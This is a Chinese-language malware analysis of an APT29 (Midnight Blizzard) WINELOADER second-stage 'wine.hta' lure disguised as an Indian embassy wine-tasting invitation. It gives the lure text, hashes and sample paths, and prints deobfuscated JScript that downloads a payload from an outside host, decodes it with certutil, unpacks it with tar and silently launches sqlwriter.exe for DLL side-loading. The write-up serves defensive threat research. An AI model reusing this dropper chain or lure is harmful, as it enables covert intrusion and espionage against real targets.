# [sample] 俄 SVR APT29（Midnight Blizzard）外交品酒会 WINELOADER 二阶段 wine.hta（WineEvent 内嵌邀请图实样）

* **攻击类型**：APT 定向鱼叉二阶段投递 · 伪装使馆图文邀请函的混淆 JScript HTA 释放器（`mshta.exe` 触发 `certutil`/`tar` 解包与白程序 DLL 侧载）
* **活跃时间与地区**：2024-03-02（首次捕获/归档，界面诱饵日期 `Friday, the February 2th at 6:30 p.m.`） · 面向欧洲驻外外交人员定向投递 · 归属俄罗斯对外情报局（SVR）关联 APT29（Midnight Blizzard / WINELOADER） · 与同日一阶段 `wine.pdf`（`3739b2ea`）构成完整配对链
* **涉事软件与样本**：伪装文件名 `wine.hta`（211,547 字节） · `<HTA:APPLICATION ID="WineEvent" APPLICATIONNAME="Data">` · 冒充身份 `The Ambassador of India`（公函编号 `No. 263/137/2024`） · 二阶段载荷下载 URL `hxxps://seeceafcleaners[.]co[.]uk/cert[.]php` · 落地释放路径 `C:\Windows\Tasks\text.txt`、`C:\Windows\Tasks\text.zip`、`C:\Windows\Tasks\sqlwriter.exe` · 恶意家族 `APT29 (Midnight Blizzard / WINELOADER)` · SHA-256：`1c7593078f69f642b3442dc558cddff4347334ed7c96cd096367afd08dca67bc` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(Midnight_Blizzard_WINELOA_1c7593078f69_1c7593078f69f642b3442dc558cddff4347334ed7c96cd096367afd08dca67bc.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(Midnight_Blizzard_WINELOA_1c7593078f69f642.hta`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：承接一阶段引流并投递伪装邀请函 HTA

* **行为序列与强迫交互**：
  1. 受害者在阅读一阶段 `wine.pdf` 后点击其中外链 `hxxps://seeceafcleaners[.]co[.]uk/wine[.]php`，从被攻陷的英国保洁公司站点下载压缩包并解压出 `wine.hta`（211,547 字节）。
  2. 攻击者诱导目标外交官双击打开 `wine.hta`，由 Windows 系统宿主进程 `mshta.exe` 加载渲染该 HTML 应用程序。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：HTA 窗口渲染使馆徽章与品酒会正式邀请页

* **行为序列与强迫交互**：
  1. `wine.hta` 窗口打开后，立即渲染居中布局（`max-width: 800px`）的正式外交邀请函界面，打消受害者疑虑：顶部居中嵌入一张 `101px × 165.991px` 的 Base64 PNG 图像，右下角右浮动嵌入一张 `142px × 148.213px` 的 Base64 PNG 图像（两张内嵌 PNG 数据占据了 211 KB 文件体积的绝大部分）。
  2. 正文展示印度驻外大使署名、公函编号、举办地点（印度官邸）、活动时间与商务休闲（`business smart`）着装要求。
* **真实诱骗原话 / 界面文案**：

> **【HTA 窗口渲染外交品酒会邀请函正文（`wine.hta` HTML 主体原文）】**
> * `"No. 263/137/2024"`（中文直译：「第 263/137/2024 号」）
> * `"The Ambassador of India has the pleasure to invite the staff of the Diplomatic mission for a wine tasting event."`（中文直译：「印度大使荣幸邀请外交使团全体工作人员参加品酒活动。」）
> * `"The event will be held at the Indian Residence."`（中文直译：「活动将在印度官邸举行。」）
> * `"Date of the event: on Friday, the February 2th at 6:30 p.m."`（中文直译：「活动日期：2 月 2 日星期五晚上 6:30。」）
> * `"Dress code: business smart"`（中文直译：「着装要求：商务休闲（Business Smart）」）

#### 阶段 3：头部混淆 JScript 静默拉取并解码压缩载荷

* **行为序列与强迫交互**：
  1. 在图形诱饵展示的同时，`<head>` 中的 `<meta http-equiv="X-UA-Compatible" content="IE=11">` 强制启用 IE11 JScript 引擎执行查表混淆脚本（数组 `_0x575da0` 与旋转译码器 `_0x12e9`/`_0x486a61`）。
  2. 脚本首先实例化 `Wscript.Shell` 对象，随后调用 `Majshkj("https://seeceafcleaners.co.uk/cert.php")` 发起异步 `XMLHttpRequest` `GET` 请求。
  3. 收到 HTTP 200 响应后，利用 `Scripting.FileSystemObject` 的 `OpenTextFile` 将响应文本（Base64 编码的压缩包）写入 `C:\Windows\Tasks\text.txt`。
  4. 调用 `Wscript.Shell.Run(..., 0)` 隐藏窗口依次执行系统自带工具：先通过 `certutil -decode C:\Windows\Tasks\text.txt C:\Windows\Tasks\text.zip` 还原 ZIP 压缩包，忙等待 3,000 毫秒（`0xbb8`）后，再调用原生 `tar -xf C:\Windows\Tasks\text.zip -C C:\Windows\Tasks\ ` 将载荷解压至系统任务目录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：拉起合法白程序执行 WINELOADER 侧载后门

* **行为序列与强迫交互**：
  1. 解压完成并再次忙等待 3,000 毫秒后，混淆脚本调用 `Wscript.Shell.Run("C:\\Windows\\Tasks\\sqlwriter.exe", 0)` 隐藏启动从压缩包释放的合法微软 `sqlwriter.exe`。
  2. 结合父级事件披露与 `WINELOADER` 典型投递链，同压缩包内释放的恶意 DLL 借助 `sqlwriter.exe` 完成白加黑 DLL 侧载加载，进而在内存中解密执行 `WINELOADER` 模块化后门并建立加密 C2 通信（注：远端 `cert.php` 返回的压缩包与 DLL 本体不在本 HTA 单文件内）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **HTA 容器声明与字符串数组旋转混淆（实样 `1c759307...hta`，211,547 字节）**：
  * 头部声明 `<meta http-equiv="X-UA-Compatible" content="IE=11">` 与 `<HTA:APPLICATION ID="WineEvent" APPLICATIONNAME="Data">`。
  * `_0x24cc` 字符串池通过十六进制转义与 IIFE 循环移位混淆所有 API 名称、文件路径与 URL。静态还原 `_0x12e9` 查表后的核心释放逻辑如下：
```javascript
var a = new ActiveXObject("Wscript.Shell");
function Majshkj(url) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var resp = xhr.response;
            var fso = new ActiveXObject("Scripting.FileSystemObject");
            var f = fso.OpenTextFile("C:\\Windows\\Tasks\\text.txt", 2, true, 0);
            f.Write(resp);
            f.close();
            a.Run("certutil -decode C:\\Windows\\Tasks\\text.txt C:\\Windows\\Tasks\\text.zip", 0);
            // 忙等待 3000ms (0xbb8)
            a.Run("tar -xf C:\\Windows\\Tasks\\text.zip -C C:\\Windows\\Tasks\\ ", 0);
            // 忙等待 3000ms (0xbb8)
            a.Run("C:\\Windows\\Tasks\\sqlwriter.exe", 0);
        }
    };
    xhr.open("GET", url, true);
    xhr.send(null);
}
Majshkj("https://seeceafcleaners.co.uk/cert.php");
```
* **HTML 视觉掩护与资产混杂手法**：
  * `<body>` 中内嵌两段超长 `data:image/png;base64,...` 图像（`width: 101px; height: 165.991px` 与 `width: 142px; height: 148.213px; float: right`），既用于伪装使馆信头与印章，又将恶意脚本隐匿在超过 200 KB 的合法 HTML/Base64 视觉数据头部。
  * **全 LOLBin 链式落地**：下载（`XMLHttpRequest`）→ 解码（`certutil -decode`）→ 解压（`tar -xf`）→ 白程序侧载（`sqlwriter.exe`）全程落在具备较高隐蔽性的 `C:\Windows\Tasks\` 目录中，且使用 `Date.now()` 忙等待替代易被沙箱加速跳过的 `WScript.Sleep`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT29（Midnight Blizzard）假欧洲外交酒会邀请与WineLoader侧载.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`1c7593078f69f642b3442dc558cddff4347334ed7c96cd096367afd08dca67bc`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(Midnight_Blizzard_WINELOA_1c7593078f69_1c7593078f69f642b3442dc558cddff4347334ed7c96cd096367afd08dca67bc.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(Midnight_Blizzard_WINELOA_1c7593078f69f642.hta`
